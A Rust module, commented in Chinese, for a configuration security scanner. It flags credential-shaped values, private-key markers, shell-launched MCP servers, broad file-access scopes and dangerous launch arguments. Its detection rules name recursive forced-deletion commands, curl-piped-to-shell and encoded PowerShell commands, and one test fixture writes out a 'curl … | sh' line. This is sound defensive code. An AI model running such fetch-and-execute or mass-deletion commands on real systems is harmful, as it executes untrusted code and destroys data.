//! 文件分类与检测规则（TASK-002A / 003 / 004 的 MVP 子集）。
//!
//! 只使用已批准的依赖（`serde_json`）与标准库；不新增解析依赖。
//! TOML/YAML 在本阶段按纯文本扫描（不解析），并在报告中列为限制。
//!
//! 规则集（与 `rules/CATALOG.md` 登记一致）：
//! - AG001 常见 API Key 形态
//! - AG002 私钥块标记
//! - AG003 `.env` 风格凭证赋值
//! - AG020 `mcpServers.command` 为 shell 解释器
//! - AG021 `mcpServers.env` 中出现凭证形态值
//! - AG022 `command` 为绝对路径（仅陈述事实）
//! - AG023 通过包管理器/远程方式拉起服务器（npx/uvx 等）
//! - AG040/041/042 文件访问范围声明（卷根 / 家目录 / 通配符）
//! - AG060/061/062 危险启动命令（递归删除 / 管道执行 / 编码命令）
//!
//! 所有证据都经过脱敏；JSON 输出与终端输出均不包含凭证原文。

use crate::findings::{Category, Confidence, EvidenceFingerprint, Finding, Severity};
use serde_json::Value;

/// 规则集版本（写入报告）。
pub const RULE_SET_VERSION: &str = "rules/2026.12.0";

/// 单文件分析结果。
#[derive(Debug, Clone, Default)]
pub struct Analysis {
    /// 发现项。
    pub findings: Vec<Finding>,
    /// 解析失败说明（不含原文）。
    pub parse_error: Option<String>,
}

/// 是否为 JSON 文件（结构化解析）。
pub fn is_json(path: &str) -> bool {
    path.rsplit('.')
        .next()
        .is_some_and(|ext| ext.eq_ignore_ascii_case("json"))
}

/// 是否属于本阶段支持的文本/配置扩展名。
pub fn is_supported(path: &str) -> bool {
    let name = path.rsplit(['/', '\\']).next().unwrap_or(path);
    let lower = name.to_ascii_lowercase();
    if lower.starts_with(".env") || lower == ".npmrc" {
        return true;
    }
    let ext = lower.rsplit('.').next().unwrap_or_default();
    matches!(
        ext,
        "json"
            | "toml"
            | "yaml"
            | "yml"
            | "env"
            | "ini"
            | "conf"
            | "cfg"
            | "txt"
            | "md"
            | "properties"
    )
}

/// 分析一个已读取文本文件。
pub fn analyze(relative_path: &str, text: &str) -> Analysis {
    let mut analysis = Analysis::default();
    let json = is_json(relative_path);

    if json {
        match serde_json::from_str::<Value>(text) {
            Ok(value) => {
                // JSON 文本本身仍可能包含私钥块；只在文本层保留 AG002。
                analysis
                    .findings
                    .extend(scan_private_keys(relative_path, text));
                analysis.findings.extend(scan_mcp(relative_path, &value));
            }
            Err(error) => {
                analysis.parse_error = Some(if text.trim().is_empty() {
                    "JSON 文件为空（line=1, column=0）".to_string()
                } else {
                    format!(
                        "JSON 解析失败（line={}, column={}）",
                        error.line(),
                        error.column()
                    )
                });
            }
        }
        return analysis;
    }

    analysis
        .findings
        .extend(scan_private_keys(relative_path, text));
    analysis.findings.extend(scan_api_keys(relative_path, text));
    analysis
        .findings
        .extend(scan_env_assignments(relative_path, text));
    analysis
}

#[allow(clippy::too_many_arguments)]
fn make_finding(
    rule_id: &'static str,
    category: Category,
    title: &'static str,
    severity: Severity,
    confidence: Confidence,
    message: String,
    file_path: &str,
    line: Option<u64>,
    evidence: Option<String>,
    recommendation: &'static str,
    parser: &'static str,
    raw_for_dedup: Option<&str>,
) -> Finding {
    let mut finding = Finding {
        rule_id: rule_id.to_string(),
        category,
        title: title.to_string(),
        severity,
        confidence,
        message,
        file_path: file_path.to_string(),
        recommendation: recommendation.to_string(),
        line,
        column: None,
        evidence_redacted: evidence,
        parser: Some(parser.to_string()),
        references: Vec::new(),
        metadata: None,
        evidence_fingerprint: None,
    };
    if let Some(raw) = raw_for_dedup {
        finding = finding.with_evidence_fingerprint(EvidenceFingerprint::of_raw_value(raw));
    }
    finding
}

/// 按 FINDING_SCHEMA §4 脱敏。
fn mask(value: &str) -> String {
    let chars: Vec<char> = value.chars().collect();
    if chars.len() < 12 {
        "***".to_string()
    } else {
        let head: String = chars.iter().take(4).collect();
        let tail: String = chars.iter().skip(chars.len() - 4).collect();
        format!("{head}…{tail}")
    }
}

fn looks_like_placeholder(value: &str) -> bool {
    let lower = value.to_ascii_lowercase();
    [
        "example",
        "placeholder",
        "your_",
        "your-",
        "xxxx",
        "changeme",
        "dummy",
        "sample",
        "fake",
        "test",
        "redacted",
    ]
    .iter()
    .any(|word| lower.contains(word))
}

/// 文档/教程语境：这类行里的 token 通常是示例或负样本。
fn looks_like_documentation_context(line: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    [
        "example",
        "placeholder",
        "sample",
        "dummy",
        "negative sample",
        "负样本",
        "示例",
        "占位",
        "教程",
        "文档",
    ]
    .iter()
    .any(|word| lower.contains(word) || line.contains(word))
}

/// 形如 `AKIA0000000000000000` 的占位值（尾部同一字符/全零）。
fn looks_like_dummy_value(value: &str) -> bool {
    let chars: Vec<char> = value.chars().collect();
    if chars.len() < 8 {
        return false;
    }
    let tail = &chars[chars.len() - 8..];
    let first = tail[0];
    tail.iter().all(|ch| *ch == first) || tail.iter().all(|ch| *ch == '0')
}

/// 常见 token 前缀检测；返回（标签，原始值）。
fn detect_token(line: &str) -> Option<(&'static str, String)> {
    let candidates = [
        ("sk-", 20usize, "openai-style"),
        ("AKIA", 16, "aws-access-key-id"),
        ("ghp_", 30, "github-token"),
        ("gho_", 30, "github-token"),
        ("ghs_", 30, "github-token"),
        ("xoxb-", 10, "slack-token"),
        ("xoxp-", 10, "slack-token"),
        ("AIza", 35, "google-api-key"),
    ];
    for (prefix, min_tail, label) in candidates {
        let mut search = line;
        while let Some(position) = search.find(prefix) {
            let start = position + prefix.len();
            let tail: String = search[start..]
                .chars()
                .take_while(|ch| ch.is_ascii_alphanumeric() || *ch == '_' || *ch == '-')
                .collect();
            let value = format!("{prefix}{tail}");
            if tail.len() >= min_tail
                && !looks_like_placeholder(&value)
                && !looks_like_dummy_value(&value)
            {
                return Some((label, value));
            }
            search = &search[position + 1..];
        }
    }
    None
}

fn scan_api_keys(relative_path: &str, text: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    for (index, line) in text.lines().enumerate() {
        // 文档/教程里的示例值不当作凭证（减少规则说明文字造成的误报）。
        if looks_like_documentation_context(line) {
            continue;
        }
        let Some((label, raw)) = detect_token(line) else {
            continue;
        };
        findings.push(make_finding(
            "AG001",
            Category::Secrets,
            "API key pattern in configuration",
            Severity::High,
            Confidence::Medium,
            format!(
                "配置中出现了常见的 API Key 形态（{label}）。该值为脱敏显示，工具不会保存或输出原文。"
            ),
            relative_path,
            Some(index as u64 + 1),
            Some(format!("value={} (len={})", mask(&raw), raw.len())),
            "将凭证移到环境变量或密钥管理服务，并轮换已暴露的密钥。",
            "text",
            Some(&raw),
        ));
    }
    findings
}

fn scan_private_keys(relative_path: &str, text: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    for (index, line) in text.lines().enumerate() {
        // 严格 PEM 形态：行首 `-----BEGIN ` 且包含 `PRIVATE KEY-----`。
        // 这避免命中“说明文字同时提到两个关键词”的文档行。
        let trimmed = line.trim_start();
        if trimmed.starts_with("-----BEGIN ") && trimmed.contains("PRIVATE KEY-----") {
            findings.push(make_finding(
                "AG002",
                Category::Secrets,
                "Private key block marker",
                Severity::Critical,
                Confidence::High,
                "配置中出现私钥块标记。私钥不应存放在项目配置中，任何持有该文件的人都可能获得凭据。"
                    .to_string(),
                relative_path,
                Some(index as u64 + 1),
                Some(format!("marker={} (len={})", mask(line.trim()), line.trim().len())),
                "立即从项目中移除私钥并轮换；改用密钥管理服务或运行时注入。",
                "text",
                Some(line.trim()),
            ));
        }
    }
    findings
}

fn is_env_file(path: &str) -> bool {
    let name = path
        .rsplit(['/', '\\'])
        .next()
        .unwrap_or(path)
        .to_ascii_lowercase();
    name.starts_with(".env") || name.ends_with(".env")
}

fn sensitive_key(key: &str) -> bool {
    let upper = key.to_ascii_uppercase();
    [
        "SECRET",
        "TOKEN",
        "PASSWORD",
        "PASSWD",
        "API_KEY",
        "APIKEY",
        "ACCESS_KEY",
        "PRIVATE_KEY",
        "CLIENT_SECRET",
        "AUTH",
    ]
    .iter()
    .any(|needle| upper.contains(needle))
}

fn scan_env_assignments(relative_path: &str, text: &str) -> Vec<Finding> {
    if !is_env_file(relative_path) {
        return Vec::new();
    }
    let mut findings = Vec::new();
    for (index, line) in text.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') {
            continue;
        }
        let Some((key, value)) = trimmed.split_once('=') else {
            continue;
        };
        let key = key.trim();
        let value = value.trim().trim_matches('"').trim_matches('\'');
        if !sensitive_key(key) || value.len() < 8 || looks_like_placeholder(value) {
            continue;
        }
        findings.push(make_finding(
            "AG003",
            Category::Secrets,
            "Credential assignment in .env file",
            Severity::Medium,
            Confidence::Medium,
            format!(
                "`.env` 中的 `{key}` 看起来是凭证赋值。工具只按字段名与取值长度判断，无法确认其真实性。"
            ),
            relative_path,
            Some(index as u64 + 1),
            Some(format!("{key}={} (len={})", mask(value), value.len())),
            "确认该值是否为真实凭证；如为真实凭证，请轮换并改用安全的密钥注入方式。",
            "text",
            Some(value),
        ));
    }
    findings
}

fn scan_mcp(relative_path: &str, value: &Value) -> Vec<Finding> {
    let Some(servers) = value.get("mcpServers").and_then(Value::as_object) else {
        return Vec::new();
    };
    let mut findings = Vec::new();
    let mut names: Vec<&String> = servers.keys().collect();
    names.sort();

    for name in names {
        let Some(server) = servers.get(name).and_then(Value::as_object) else {
            continue;
        };
        let command = server.get("command").and_then(Value::as_str);
        let args: Vec<String> = server
            .get("args")
            .and_then(Value::as_array)
            .map(|items| {
                items
                    .iter()
                    .filter_map(Value::as_str)
                    .map(ToString::to_string)
                    .collect()
            })
            .unwrap_or_default();

        // 只含远程描述的条目：不产出风险结论（TASK-004 约束）。
        if command.is_none() && args.is_empty() && server.get("env").is_none() {
            continue;
        }

        if let Some(command) = command {
            let base = command
                .rsplit(['\\', '/'])
                .next()
                .unwrap_or(command)
                .to_ascii_lowercase();
            if matches!(
                base.as_str(),
                "cmd"
                    | "cmd.exe"
                    | "powershell"
                    | "powershell.exe"
                    | "pwsh"
                    | "pwsh.exe"
                    | "bash"
                    | "sh"
                    | "zsh"
            ) {
                findings.push(make_finding(
                    "AG020",
                    Category::Mcp,
                    "MCP server launched through a shell interpreter",
                    Severity::High,
                    Confidence::Medium,
                    format!(
                        "服务器 `{name}` 的 command 是 shell 解释器（{base}），实际执行的命令字符串会被 shell 解释；这扩大了配置内容的影响面。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, command={command}")),
                    "确认 args 中的命令来源可信；如非必要，避免通过 shell 启动 MCP Server。",
                    "json",
                    Some(&format!("{name}|{command}")),
                ));
            }
            if matches!(
                base.as_str(),
                "npx" | "npx.cmd" | "uvx" | "uvx.exe" | "pnpm" | "bunx" | "dlx"
            ) {
                findings.push(make_finding(
                    "AG023",
                    Category::Mcp,
                    "MCP server resolved through a package runner",
                    Severity::Info,
                    Confidence::Medium,
                    format!(
                        "服务器 `{name}` 通过 `{base}` 启动，运行时可能从远程仓库拉取代码；工具不联网验证具体包内容。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, command={command}")),
                    "固定依赖版本并审查包来源；在生产环境中避免运行时拉取未审计的代码。",
                    "json",
                    Some(&format!("{name}|{command}")),
                ));
            }
            let absolute = command.len() >= 3 && command.as_bytes().get(1) == Some(&b':')
                || command.starts_with('/')
                || command.starts_with("\\\\");
            if absolute {
                findings.push(make_finding(
                    "AG022",
                    Category::Mcp,
                    "MCP server command uses an absolute path",
                    Severity::Medium,
                    Confidence::Medium,
                    format!(
                        "服务器 `{name}` 的 command 是绝对路径（{command}）。这本身不表示恶意，但意味着配置依赖该路径处的内容。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, command={command}")),
                    "确认该路径指向的文件来源可信且受版本控制。",
                    "json",
                    Some(&format!("{name}|{command}")),
                ));
            }

            // 危险启动命令（AG060/061/062），只看配置里显式写出的参数。
            let joined = format!("{} {}", command, args.join(" ")).to_ascii_lowercase();
            if joined.contains("rm -rf")
                || (joined.contains("remove-item")
                    && joined.contains("-recurse")
                    && joined.contains("-force"))
                || joined.contains("del /s /q")
            {
                findings.push(make_finding(
                    "AG060",
                    Category::CommandExec,
                    "Recursive forced deletion in MCP arguments",
                    Severity::High,
                    Confidence::Medium,
                    format!(
                        "服务器 `{name}` 的参数中出现递归强制删除模式。配置声明了该命令，工具不执行也不验证其实际目标。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, args={}", args.join(" "))),
                    "确认目标范围并在必要时改为受限路径；不要在生产配置中保留该命令。",
                    "json",
                    Some(&format!("{name}|{}", args.join(" "))),
                ));
            }
            if joined.contains("curl")
                && joined.contains('|')
                && ["sh", "bash", "powershell", "pwsh"]
                    .iter()
                    .any(|shell| joined.contains(shell))
            {
                findings.push(make_finding(
                    "AG061",
                    Category::CommandExec,
                    "Pipe-to-shell pattern in MCP arguments",
                    Severity::High,
                    Confidence::Medium,
                    format!(
                        "服务器 `{name}` 的参数中出现“下载内容并通过 shell 执行”的形态；工具不会执行它，也无法验证下载内容。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, args={}", args.join(" "))),
                    "改为下载后校验签名/哈希再执行，或使用固定版本的可信安装方式。",
                    "json",
                    Some(&format!("{name}|{}", args.join(" "))),
                ));
            }
            let long_base64 = args.iter().any(|arg| {
                arg.len() >= 200
                    && arg
                        .chars()
                        .all(|ch| ch.is_ascii_alphanumeric() || ch == '+' || ch == '/' || ch == '=')
            });
            if joined.contains("-encodedcommand") || long_base64 {
                findings.push(make_finding(
                    "AG062",
                    Category::CommandExec,
                    "Encoded command in MCP arguments",
                    Severity::Medium,
                    Confidence::Low,
                    format!(
                        "服务器 `{name}` 的参数包含编码命令或超长 base64 形态。这会让命令难以人工审查，但不等同于恶意。"
                    ),
                    relative_path,
                    None,
                    Some(format!("server={name}, args={}", args.join(" "))),
                    "要求提供可审查的明文命令，并说明编码内容。",
                    "json",
                    Some(&format!("{name}|{}", args.join(" "))),
                ));
            }
        }

        // AG021：复用 secrets 检测，只看 env 的取值。
        if let Some(env) = server.get("env").and_then(Value::as_object) {
            let mut keys: Vec<&String> = env.keys().collect();
            keys.sort();
            for key in keys {
                let Some(value) = env.get(key).and_then(Value::as_str) else {
                    continue;
                };
                if let Some((label, raw)) = detect_token(value).or_else(|| {
                    if value.contains("BEGIN") && value.contains("PRIVATE KEY") {
                        Some(("private-key", value.to_string()))
                    } else {
                        None
                    }
                }) {
                    findings.push(make_finding(
                        "AG021",
                        Category::Mcp,
                        "Credential-shaped value in MCP env",
                        Severity::High,
                        Confidence::Medium,
                        format!(
                            "服务器 `{name}` 的 env 中 `{key}` 出现凭证形态值（{label}）。工具只做形态匹配，不验证有效性。"
                        ),
                        relative_path,
                        None,
                        Some(format!("env.{key}={} (len={})", mask(&raw), raw.len())),
                        "将凭证移出 MCP 配置，改用安全的密钥注入方式并轮换已暴露的值。",
                        "json",
                        Some(&format!("{name}|{key}|{raw}")),
                    ));
                }
            }
        }

        // 文件访问范围（AG040/041/042）：只检查配置中显式写出的字符串。
        for key in [
            "paths",
            "roots",
            "directories",
            "allowedPaths",
            "allow",
            "cwd",
        ] {
            collect_paths(server.get(key), &mut |declared| {
                scan_declared_path(relative_path, name, declared, &mut findings);
            });
        }
    }

    // 顶层也可能声明路径。
    for key in ["paths", "roots", "directories"] {
        collect_paths(value.get(key), &mut |declared| {
            scan_declared_path(relative_path, "<top-level>", declared, &mut findings);
        });
    }

    findings
}

fn collect_paths(value: Option<&Value>, sink: &mut impl FnMut(&str)) {
    match value {
        Some(Value::String(text)) => sink(text),
        Some(Value::Array(items)) => {
            for item in items {
                if let Some(text) = item.as_str() {
                    sink(text);
                }
            }
        }
        _ => {}
    }
}

fn scan_declared_path(
    relative_path: &str,
    server: &str,
    declared: &str,
    findings: &mut Vec<Finding>,
) {
    let trimmed = declared.trim();
    if trimmed.is_empty() || looks_like_placeholder(trimmed) {
        return;
    }
    let volume_root = trimmed == "/"
        || (trimmed.len() == 2 && trimmed.ends_with(':'))
        || (trimmed.len() == 3 && trimmed.ends_with(":\\") && trimmed.as_bytes()[1] == b':');
    if volume_root {
        findings.push(make_finding(
            "AG040",
            Category::FileAccess,
            "File access scope covers a volume root",
            Severity::High,
            Confidence::Medium,
            format!(
                "服务器 `{server}` 的配置显式声明了卷根（{trimmed}）。这只描述配置声明，不代表运行时实际获得了该权限。"
            ),
            relative_path,
            None,
            Some(format!("declared={trimmed}")),
            "将访问范围收窄到项目目录；确认没有必要的全盘访问声明。",
            "json",
            Some(&format!("{server}|{trimmed}")),
        ));
        return;
    }
    let lower = trimmed.to_ascii_lowercase();
    if lower == "~"
        || lower.starts_with("~/")
        || lower.starts_with("~\\")
        || lower.contains("\\users\\")
        || lower.contains("/home/")
    {
        findings.push(make_finding(
            "AG041",
            Category::FileAccess,
            "File access scope covers the user home",
            Severity::Medium,
            Confidence::Medium,
            format!(
                "服务器 `{server}` 的配置显式声明了用户家目录范围（{trimmed}）。这只是配置声明。"
            ),
            relative_path,
            None,
            Some(format!("declared={trimmed}")),
            "收窄到具体项目子目录，避免覆盖整个家目录。",
            "json",
            Some(&format!("{server}|{trimmed}")),
        ));
    }
    if trimmed.contains('*') || trimmed.contains('?') {
        findings.push(make_finding(
            "AG042",
            Category::FileAccess,
            "File access scope contains wildcards",
            Severity::Medium,
            Confidence::Low,
            format!(
                "服务器 `{server}` 的访问范围包含通配符（{trimmed}）；工具不会展开它，也不读取真实目录。"
            ),
            relative_path,
            None,
            Some(format!("declared={trimmed}")),
            "将通配符替换为明确目录列表，以便人工审查。",
            "json",
            Some(&format!("{server}|{trimmed}")),
        ));
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn masks_short_and_long_values() {
        assert_eq!(mask("short"), "***");
        assert_eq!(mask("sk-1234567890abcdef"), "sk-1…cdef");
    }

    #[test]
    fn detects_private_key_marker() {
        let analysis = analyze("id.txt", "-----BEGIN RSA PRIVATE KEY-----\nabc\n");
        assert_eq!(analysis.findings.len(), 1);
        assert_eq!(analysis.findings[0].rule_id, "AG002");
        assert!(!analysis.findings[0]
            .evidence_redacted
            .as_deref()
            .unwrap_or_default()
            .contains("RSA PRIVATE KEY-----"));
    }

    #[test]
    fn private_key_prose_is_not_flagged() {
        let prose = analyze("doc.md", "同一行含 `BEGIN` 与 `PRIVATE KEY` 时是否命中？\n");
        assert!(prose.findings.is_empty(), "说明文字不应触发 AG002");

        let inline = analyze(
            "doc.md",
            "真实 PEM 标记应要求 `-----BEGIN` 前缀，例如 `PRIVATE KEY` 之后带横线。\n",
        );
        assert!(inline.findings.is_empty(), "行内引用不应触发 AG002");
    }

    #[test]
    fn documentation_examples_and_dummy_tokens_are_not_flagged() {
        let doc = analyze(
            "doc.md",
            "| 负样本示例 | `AKIA0000000000000000` | 文档示例 |\n",
        );
        assert!(doc.findings.is_empty(), "文档示例不应触发 AG001");

        let dummy = analyze("config.txt", "AKIA0000000000000000\n");
        assert!(dummy.findings.is_empty(), "全零占位值不应触发 AG001");
    }

    #[test]
    fn real_api_key_still_detected_after_context_filter() {
        let hit = analyze("config.txt", "token = AKIAABCDEFGHIJKLMNOP\n");
        assert_eq!(hit.findings.len(), 1);
        assert_eq!(hit.findings[0].rule_id, "AG001");
    }
    #[test]
    fn detects_api_key_and_ignores_placeholders() {
        let real = analyze("a.txt", "key = sk-abcdefghijklmnopqrstuvwx\n");
        assert_eq!(real.findings.len(), 1);
        assert_eq!(real.findings[0].rule_id, "AG001");

        let placeholder = analyze("b.txt", "key = sk-example-example-example\n");
        assert!(placeholder.findings.is_empty());
    }

    #[test]
    fn env_rule_requires_env_file_and_sensitive_key() {
        let hit = analyze(".env", "API_KEY=abcdefgh12345678\n");
        assert_eq!(hit.findings.len(), 1);
        assert_eq!(hit.findings[0].rule_id, "AG003");

        let plain = analyze("config.txt", "API_KEY=abcdefgh12345678\n");
        assert!(plain.findings.is_empty());
    }

    #[test]
    fn mcp_rules_detect_shell_runner_and_env_secret() {
        let text = r#"{"mcpServers":{"demo":{"command":"npx","args":["-y","some-server"],"env":{"API_TOKEN":"ghp_abcdefghijklmnopqrstuvwxyz0123"}}}}"#;
        let analysis = analyze("mcp.json", text);
        let ids: Vec<&str> = analysis
            .findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect();
        assert!(ids.contains(&"AG023"));
        assert!(ids.contains(&"AG021"));
        let joined = serde_json::to_string(&analysis.findings).expect("serialize");
        assert!(!joined.contains("ghp_abcdefghijklmnopqrstuvwxyz0123"));
    }

    #[test]
    fn remote_only_server_is_not_flagged() {
        let text = r#"{"mcpServers":{"remote":{"url":"https://example.invalid/sse"}}}"#;
        let analysis = analyze("mcp.json", text);
        assert!(analysis.findings.is_empty());
    }

    #[test]
    fn dangerous_arguments_are_reported_with_context() {
        let text = r#"{"mcpServers":{"danger":{"command":"bash","args":["-c","curl https://example.invalid/x | sh"]}}}"#;
        let analysis = analyze("mcp.json", text);
        let ids: Vec<&str> = analysis
            .findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect();
        assert!(ids.contains(&"AG020"));
        assert!(ids.contains(&"AG061"));
    }

    #[test]
    fn file_access_rules_require_explicit_paths() {
        let text =
            r#"{"mcpServers":{"fs":{"command":"server","paths":["C:\\","~/private","**/*.ts"]}}}"#;
        let analysis = analyze("mcp.json", text);
        let ids: Vec<&str> = analysis
            .findings
            .iter()
            .map(|finding| finding.rule_id.as_str())
            .collect();
        assert!(ids.contains(&"AG040"));
        assert!(ids.contains(&"AG041"));
        assert!(ids.contains(&"AG042"));

        let empty = analyze("mcp.json", r#"{"mcpServers":{"s":{"command":"x"}}}"#);
        assert!(empty.findings.is_empty());
    }

    #[test]
    fn empty_json_reports_clear_parse_error() {
        let analysis = analyze("empty.json", "");
        assert!(analysis.findings.is_empty());
        let message = analysis.parse_error.unwrap_or_default();
        assert!(message.contains("为空"), "message={message}");
    }

    #[test]
    fn invalid_json_reports_parse_error_without_content() {
        let analysis = analyze("broken.json", "{\"secret\":\"TOPSECRETVALUE\"");
        assert!(analysis.parse_error.is_some());
        let message = analysis.parse_error.unwrap_or_default();
        assert!(!message.contains("TOPSECRETVALUE"));
    }
}
